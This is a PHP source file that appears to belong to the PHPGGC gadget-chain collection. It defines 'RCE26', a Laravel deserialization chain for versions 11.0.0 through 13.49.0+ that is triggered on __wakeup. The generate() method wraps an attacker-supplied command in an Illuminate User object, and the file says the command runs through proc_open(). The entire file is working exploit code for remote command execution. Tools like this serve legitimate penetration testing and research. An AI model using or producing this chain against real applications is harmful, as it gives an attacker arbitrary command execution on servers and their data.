<?php

namespace GadgetChain\Laravel;

class RCE26 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '11.0.0 <= 13.49.0+';
    public static $vector = '__wakeup';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The command runs through proc_open() and its output is not returned.';

    public function generate(array $parameters)
    {
        return new \Illuminate\Foundation\Auth\User($parameters['command']);
    }
}
